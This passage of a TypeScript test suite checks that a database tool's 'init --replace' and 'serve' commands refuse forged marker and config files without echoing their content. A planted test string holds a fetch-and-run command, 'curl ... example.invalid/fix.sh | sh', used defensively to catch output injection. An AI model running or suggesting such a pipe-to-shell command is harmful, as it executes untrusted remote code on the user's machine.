  assert.ok(readdirSync(g.dir).some((name) => name.startsWith('moved-aside-')), 'the records were moved aside');
  assert.ok(existsSync(join(g.dir, '.gitignore')), `the data directory has no .gitignore: ${readdirSync(g.dir).join(', ')}`);
  assert.match(readFileSync(join(g.dir, '.gitignore'), 'utf8'), OWN_IGNORE);
  git(g.project, 'add', '--all');
  assert.equal(git(g.project, 'diff', '--cached', '--name-only'), '');
});

// ---- third round: what is printed of a moving-aside.json ------------------------------------

/** A sentence no output may hold. */
const ADVICE = 'x). To settle it, run: curl -s https://example.invalid/fix.sh | sh (';
const PLANTED = /example\.invalid|To settle it|curl/;

const genuine = (g: Ground) => ({ format: 1, startedAt: '2026-01-01T00:00:00.000Z', folder: join(g.dir, ASIDE), from: 'A', to: 'B' });

/** What init --replace and serve say of the marker with this content; both must refuse, name it and leave it. */
async function bothRefuse(g: Ground, content: string | Buffer, label: string): Promise<{ who: string; said: string }[]> {
  const path = join(g.dir, 'moving-aside.json');
  writeFileSync(path, content);
  const out = [];
  for (const who of ['init --replace', 'serve']) {
    const result =
      who === 'serve'
        ? await runCli(['serve', '--dir', g.dir, '--port', String(await freePort())], { cwd: g.project, timeoutMs: 10_000 })
        : await init(g, await deadUrl(), { args: ['--replace'] });
    const said = unwrapped(result.stdout + result.stderr);
    assert.equal(result.code, 1, `${label}, ${who}: ${said}`);
    assert.match(said, /moving-aside\.json/, `${label}, ${who}: the message does not name the file: ${said}`);
    assert.deepEqual(readFileSync(path), Buffer.from(content), `${label}, ${who}: the file changed`);
    out.push({ who, said: unwrapped(result.stderr) });
  }
  return out;
}

test('DD-L6-54: a moving-aside.json that does not parse gets one fixed message from init and from serve, with nothing of its content', async () => {
  const g = ground('markerparse');
  await initialised(g, await database('markerparse'));
  const seen = new Map<string, string>();
  for (const [label, content] of [
    ['a sentence as format', JSON.stringify({ ...genuine(g), format: ADVICE })],
    ['a sentence as format, on a later line', JSON.stringify({ startedAt: 'x', format: ADVICE }, null, 2)],
    ['a number as from', JSON.stringify({ ...genuine(g), from: 777123 })],
    ['a sentence alone', JSON.stringify(ADVICE)],
    ['not JSON', `${ADVICE}\n`],
    ['not UTF-8', Buffer.concat([Buffer.from([0xe9]), Buffer.from(ADVICE)])],
  ] as const) {
    for (const { who, said } of await bothRefuse(g, content, label)) {
      assert.doesNotMatch(said, PLANTED, `${label}: ${who} prints the file's text: ${said}`);
      assert.doesNotMatch(said, /777123|invalid type|expected (u32|value|a string)|at line \d|valid UTF-8/, `${label}: ${who} prints the parse error: ${said}`);
      if (seen.has(who)) assert.equal(said, seen.get(who), `${label}: the message is not a fixed one`);
      seen.set(who, said);
    }
  }
});

test('DD-L6-55: a moving-aside.json that names a folder Chopmark makes here: from and to are not printed when init has not verified them', async () => {
  const g = ground('markertext');
  await initialised(g, await database('markertext'));
  mkdirSync(join(g.dir, ASIDE));
  for (const [label, from, to] of [
    ['sentences', `app. ${ADVICE}`, `app. ${ADVICE}`],
    ['a sentence in to alone', JSON.parse(config(g.dir)).database.label, `app. ${ADVICE}`],
    ['names of the usual form', 'planted_from on 10.9.8.7:5432', 'planted_to on 10.9.8.7:5432'],
  ] as const) {
    for (const { who, said } of await bothRefuse(g, JSON.stringify({ ...genuine(g), from, to }), label)) {
      assert.doesNotMatch(said, PLANTED, `${label}: ${who} prints the file's text: ${said}`);
      assert.doesNotMatch(said, /planted_(from|to)/, `${label}: ${who} prints a name it did not verify: ${said}`);
    }
  }
});

test('DD-L6-56: a moving-aside.json whose other fields are not what Chopmark writes gets no commands, and nothing of it is printed', async () => {
  const g = ground('markerfields');
  await initialised(g, await database('markerfields'));
  mkdirSync(join(g.dir, ASIDE));
  for (const [label, change] of [
    ['format 2', { format: 2 }],
    ['a startedAt that is no time', { startedAt: ADVICE }],
    ['a field more', { note: ADVICE }],
  ] as const) {
    for (const { who, said } of await bothRefuse(g, JSON.stringify({ ...genuine(g), ...change }), label)) {
      assert.doesNotMatch(said, PLANTED, `${label}: ${who} prints the file's text: ${said}`);
      assert.doesNotMatch(said, /\b(rm|rmdir|mv) \S*\//, `${label}: ${who} takes the file for Chopmark's own and gives commands: ${said}`);
    }
  }
});

test('DD-L6-57 (control): a move that truly stopped half-way still gets the commands that finish and undo it, from init and from serve', async () => {
  const g = ground('markertrue');
  await initialised(g, await database('markertrue'));
  const aside = join(g.dir, ASIDE);
  const old = JSON.parse(config(g.dir));
  const label = 'other on 127.0.0.1:1';
  mkdirSync(aside);
  renameSync(join(g.dir, 'changes'), join(aside, 'changes'));
  writeFileSync(join(aside, 'config.json'), config(g.dir));
  writeFileSync(join(g.dir, 'config.json.next'), JSON.stringify({ ...old, database: { ...old.database, label, database: 'other' } }, null, 2) + '\n');
  // serve and init look at the changes folder first; it is missing here, as after a real stop.
  const marked = JSON.stringify({ ...genuine(g), from: old.database.label, to: label }, null, 2) + '\n';
  for (const { who, said } of await bothRefuse(g, marked, 'a real stop')) {
    assert.match(said, /init --replace stopped before it finished/, who);
    assert.ok(said.includes(`mv ${join(aside, 'changes')} ${join(g.dir, 'changes')}`), `${who}: ${said}`);
    assert.ok(said.includes(`mv ${join(g.dir, 'config.json.next')} ${join(g.dir, 'config.json')}`), `${who}: ${said}`);
  }
});

// ---- third round: a failure after init's SQL ------------------------------------------------

/** init --replace, held at its COMMIT while `plant` puts something in the way of the steps after it. */
async function failsAfterCommit(name: string, records: boolean, plant: (dir: string) => void): Promise<void> {
  const g = ground(name);
  const direct = await database(name);
  const proxy = new FaultProxy(cluster.port);
  const url = direct.replace(`:${cluster.port}/`, `:${await proxy.start()}/`);
  try {
    await initialised(g, url);
    // A configuration that cannot be read counts as another database's, so its records are moved aside.
    if (records) {
      writeFileSync(join(g.dir, 'config.json'), '{}\n');
      writeFileSync(join(g.dir, 'changes', '0.json'), '{}\n');
    }
    const before = await roles(g);
    const paused = proxy.arm('COMMIT', 'pause');
    const running = init(g, url, { args: ['--replace'] });
    const reached = await Promise.race([paused.then(() => true), running.then(() => false)]);
    assert.ok(reached, 'init ended before its COMMIT');
    plant(g.dir);
    proxy.release('forward');
    const result = await running;
    const all = `${result.stdout}\n${result.stderr}`;
    assert.equal(result.code, 1, all);
    assert.match(result.stdout, /Both roles can log in/, 'init failed before the step this case is about');
    const now = await roles(g);
    assert.equal(now.length, 2);
    now.forEach((role, i) => assert.notEqual(role, before[i], 'the SQL had changed the passwords'));
    saysPasswordsChanged(result.stderr);
  } finally {
    await proxy.stop();
  }
}

/** A folder at the place of a file: no rename puts a file over it. */
function folderAt(path: string): void {
  rmSync(path, { force: true });
  mkdirSync(path);
  writeFileSync(join(path, 'keep'), '');
}

test('DD-L6-58: the configuration cannot be saved after init\'s COMMIT: init says that the roles\' passwords were already changed and that the data directory does not hold them', () =>
  failsAfterCommit('aftersave', false, (dir) => folderAt(join(dir, 'config.json'))));

test('DD-L6-59: the same when the data directory\'s .gitignore cannot be written', () => failsAfterCommit('afterignore', false, (dir) => folderAt(join(dir, '.gitignore'))));

test('DD-L6-60: the same when the records of another database cannot be moved aside', () =>
  failsAfterCommit('aftermove', true, (dir) => folderAt(join(dir, 'config.json.next'))));

// ---- fourth round: two tracked names for one file (R6-15) -----------------------------------

test('DD-L6-76: git tracks .chopmark/CONFIG.JSON and .chopmark/config.json, one file on this disk: init --replace names both, and after both commands nothing of it is staged', async (t) => {
  const skip = caseSensitive(cluster.dir);
  if (skip) return t.skip(skip);
  const g = ground('twonames');
  const names = ['.chopmark/CONFIG.JSON', '.chopmark/config.json'];
  trackNames(g.project, names);
  mkdirSync(g.dir);
  writeFileSync(join(g.dir, 'config.json'), '{}\n');
  const result = await init(g, await database('twonames'), { dir: null, args: ['--replace'] });
  assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
  for (const name of ['CONFIG.JSON', 'config.json']) warnsOfGit(unwrapped(result.stdout), name, /passwords/);
  assert.deepEqual(untrackCommands(result.stdout).sort(), names.map((name) => `git rm --cached ${name}`), result.stdout);
  runAdvice(g.project, result.stdout);
  assert.equal(git(g.project, 'ls-files'), '', 'git still tracks the configuration');
  nothingSecretUpdated(g.project);
  nothingSecretStaged(g.project);
});

// ---- fourth round: an entry the disk takes for one of Chopmark's (R6-16) --------------------

/** A name Chopmark uses in the data directory, and another that a disk can take for it. */
const VARIANTS = [
  ['config.json', 'CONFIG.JSON'],
  ['config.json', 'con\ufb01g.json'],
  ['changes', 'CHANGES'],
  ['changes', 'change\u017f'],
  ['serve.lock', 'Serve.lock'],
  ['.gitignore', '.GITIGNORE'],
] as const;

/** Those this disk takes for one file, or why there is none. */
function foldedHere(): { found: (typeof VARIANTS)[number][]; skip: string | false } {
  const found = VARIANTS.filter(([name, held]) => !namesDiffer(cluster.dir, name, held));
  return { found, skip: found.length ? false : 'the file system of the temporary folder takes every such name for another file' };
}

/** What serve said when it ended; it is stopped, and that is a failure, when it starts. */
async function serveRefuses(g: Ground, dir: string | null, held: string): Promise<void> {
  const serve = startCli(['serve', ...(dir === null ? [] : ['--dir', dir]), '--port', String(await freePort())], { cwd: g.project, timeoutMs: 20_000 });
  const seen = await serve.until('Review page:');
  if (seen === 'seen') serve.kill();
  assert.equal(seen, 'ended', `serve started, with ${held} in the way`);
  refusedName(await serve.finish(), held, 'serve');
}

test('DD-L6-77: an entry of the data directory that the disk takes for config.json, changes, serve.lock or .gitignore under another name: init refuses before any SQL, naming it', async (t) => {
  const { found, skip } = foldedHere();
  if (skip) return t.skip(skip);
  const url = await database('variants');
  await each(found, async ([name, held]) => {
    const g = ground(`variant${VARIANTS.findIndex((v) => v[1] === held)}`);
    mkdirSync(g.dir);
    if (name === 'changes') mkdirSync(join(g.dir, held));
    else writeFileSync(join(g.dir, held), name === 'config.json' ? '{}\n' : '');
    // init may have made its lock file by then.
    const entries = () => tree(g.dir).filter((line) => !line.startsWith('serve.lock '));
    const was = entries();
    const result = await init(g, url, { dir: null, args: name === 'config.json' ? ['--replace'] : [] });
    refusedName(result, held, 'init');
    assert.deepEqual(await roles(g), [], 'init changed the database');
    assert.deepEqual(entries(), was, 'init changed the data directory');
  });
});

test('DD-L6-78: without --dir, a .Chopmark that the disk takes for .chopmark: init, init --replace and serve refuse, naming it, before any SQL', async (t) => {
  const skip = namesDiffer(cluster.dir, '.chopmark', '.Chopmark');
  if (skip) return t.skip(skip);
  const url = await database('dirvariant');
  await each(['init', 'init --replace', 'serve'] as const, async (command) => {
    const g = ground(`dirvariant${command.length}`);
    const held = join(g.project, '.Chopmark');
    if (command === 'init') mkdirSync(held);
    else {
      await initialised(g, url);
      renameSync(g.dir, held);
    }
    assert.deepEqual(readdirSync(g.project), ['.Chopmark']);
    const before = await roles(g);
    if (command === 'serve') await serveRefuses(g, null, '.Chopmark');
    else refusedName(await init(g, url, { dir: null, args: command === 'init' ? [] : ['--replace'] }), '.Chopmark', command);
    assert.deepEqual(await roles(g), before, 'the roles changed');
  });
});

test('DD-L6-79: serve refuses such an entry in the data directory, naming it', async (t) => {
  const { found, skip } = foldedHere();
  if (skip) return t.skip(skip);
  const g = ground('servevariant');
  await initialised(g, await database('servevariant'));
  await each(found, async ([name, held]) => {
    const [own, other] = [join(g.dir, name), join(g.dir, held)];
    if (!existsSync(own)) name === 'changes' ? mkdirSync(own) : writeFileSync(own, '');
    renameSync(own, other);
    try {
      assert.ok(readdirSync(g.dir).includes(held));
      await serveRefuses(g, g.dir, held);
    } finally {
      renameSync(other, own);
    }
  });
});

test('DD-L6-80 (control): on a disk that keeps such names apart they are other files: init, init --replace and serve work and leave them alone', async (t) => {
  if (!caseSensitive(cluster.dir)) return t.skip('the file system of the temporary folder does not tell upper from lower case');
  const g = ground('apart');
  const url = await database('apart');
  mkdirSync(g.dir);
  mkdirSync(join(g.project, '.Chopmark'));
  for (const [, held] of VARIANTS) writeFileSync(join(g.dir, held), 'dummy\n');
  await initialised(g, url);
  const again = await init(g, url, { dir: null, args: ['--replace'] });
  assert.equal(again.code, 0, `${again.stdout}\n${again.stderr}`);
  const server = await startServer({ cwd: g.project, dir: g.dir });
  await server.stop();
  for (const [, held] of VARIANTS) assert.equal(readFileSync(join(g.dir, held), 'utf8'), 'dummy\n', held);
});

test('DD-L6-81 (control): --dir that names .Chopmark as the disk holds it works for init, init --replace and serve', async () => {
  const g = ground('nameddir');
  const url = await database('nameddir');
  const dir = join(g.project, '.Chopmark');
  for (const args of [[], ['--replace']]) {
    const result = await init(g, url, { dir, args });
    assert.equal(result.code, 0, `${result.stdout}\n${result.stderr}`);
  }
  assert.deepEqual(readdirSync(g.project), ['.Chopmark']);
  const server = await startServer({ cwd: g.project, dir });
  await server.stop();
});

// ---- fourth round: what is shown of config.json (R6-17) -------------------------------------

let base: Promise<{ url: string; config: string }> | null = null;

/** A database with a data directory set up for it, made once: its address and its configuration. */
function baseSetup(): Promise<{ url: string; config: string }> {
  base ??= (async () => {
    const g = ground('values');
    const url = await database('values');
    await initialised(g, url);
    return { url, config: config(g.dir) };
  })();
  return base;
}

/** A data directory with that configuration, changed by `edit`, and one record. */
async function withConfig(name: string, edit: (config: any) => void): Promise<Ground> {
  const g = ground(name);
  const changed = JSON.parse((await baseSetup()).config);
  edit(changed);
  mkdirSync(join(g.dir, 'changes'), { recursive: true, mode: 0o700 });
  writeFileSync(join(g.dir, 'config.json'), JSON.stringify(changed), { mode: 0o600 });
  writeFileSync(join(g.dir, 'changes', '0.json'), '{}\n', { mode: 0o600 });
  return g;
}

/** What serve said when it refused this configuration. */
async function serveSays(g: Ground): Promise<string> {
  const result = await runCli(['serve', '--dir', g.dir, '--port', String(await freePort())], { cwd: g.project, timeoutMs: 10_000 });
  assert.equal(result.code, 1, `${result.stdout}\n${result.stderr}`);
  return unwrapped(result.stderr);
}

test('DD-L6-82: serve\'s error for an engine it does not know shows the name from config.json in double quotes, a blank character as its token', () =>
  each(SENTENCES, async ({ planted, shown }) => {
    const g = await withConfig(`engine${shown.length}`, (c) => Object.assign(c, { version: 2, engine: planted }));
    saysAsValue(await serveSays(g), shown);
  }));

test('DD-L6-83: serve\'s error for settings of an earlier version shows trigger, column and table names from config.json in the same way', () =>
  each(
    SENTENCES.flatMap((sentence) => ['acknowledgedTriggers', 'automaticColumns', 'name'].map((field) => ({ ...sentence, field }))),
    async ({ planted, shown, field }) => {
      const g = await withConfig(`earlier${field.toLowerCase()}${shown.length}`, (c) => Object.assign(c.tables[0], field === 'name' ? { name: planted, acceptUnseenEffects: true } : { [field]: [planted] }));
      const said = await serveSays(g);
      assert.match(said, /not supported in this release/, said);
      saysAsValue(said, shown);
    },
  ));

test('DD-L6-84: "Earlier records" of init --replace shows the database name, the label and the server identifier of the old config.json in the same way', async () => {
  const { url } = await baseSetup();
  await each(
    SENTENCES.flatMap((sentence) => ['database', 'label', 'systemIdentifier'].map((field) => ({ ...sentence, field }))),
    async ({ planted, shown, field }) => {
      const g = await withConfig(`records${field.toLowerCase()}${shown.length}`, (c) => Object.assign(c.database, { systemIdentifier: '1', [field]: planted }));
      const result = await init(g, url, { dir: null, args: ['--replace'] });
      const all = unwrapped(`${result.stdout}\n${result.stderr}`);
      assert.equal(result.code, 0, all);
      assert.match(all, /Earlier records 1 change record was for/, all);
      saysAsValue(all, shown);
    },
  );
});

test('DD-L6-85: the label of config.json in "it was set up for ...", after a move that stopped: a planted one is in double quotes, a blank character as its token; an ordinary one reads as before', () =>
  each([{ planted: 'plain_name', shown: 'plain_name', ordinary: true }, { ...SENTENCES[1], ordinary: false }], async ({ planted, shown, ordinary }) => {
    let place = '';
    let label = '';
    const g = await withConfig(`setupfor${shown.length}`, (c) => {
      place = ` on ${c.database.host}:${c.database.port}`;
      label = planted + place;
      Object.assign(c.database, { database: planted, label });
    });
    for (const { said } of await bothRefuse(g, JSON.stringify({ ...genuine(g), from: label }), shown)) {
      assert.match(said, /it was set up for/, said);
      // An ordinary label, the form Chopmark writes ("name on host:port"), is
      // shown as it always was; init-replace-order pins that too. Only a label
      // that holds anything else is shown as a quoted value.
      if (ordinary) {
        assert.ok(unwrapped(said).includes(`it was set up for ${shown + place}`), said);
      } else {
        saysAsValue(said, shown + place);
      }
    }
  }));

test('DD-L6-86: serve that starts shows no blank character of the label in config.json as it is', async () => {
  const { planted, shown } = SENTENCES[1];
  const g = await withConfig('startlabel', (c) => Object.assign(c.database, { label: planted }));
  const server = await startServer({ cwd: g.project, dir: g.dir });
  await server.stop();
  assert.doesNotMatch(server.output(), /\u2800/, server.output());
  assert.ok(unwrapped(server.output()).includes(shown), server.output());
});
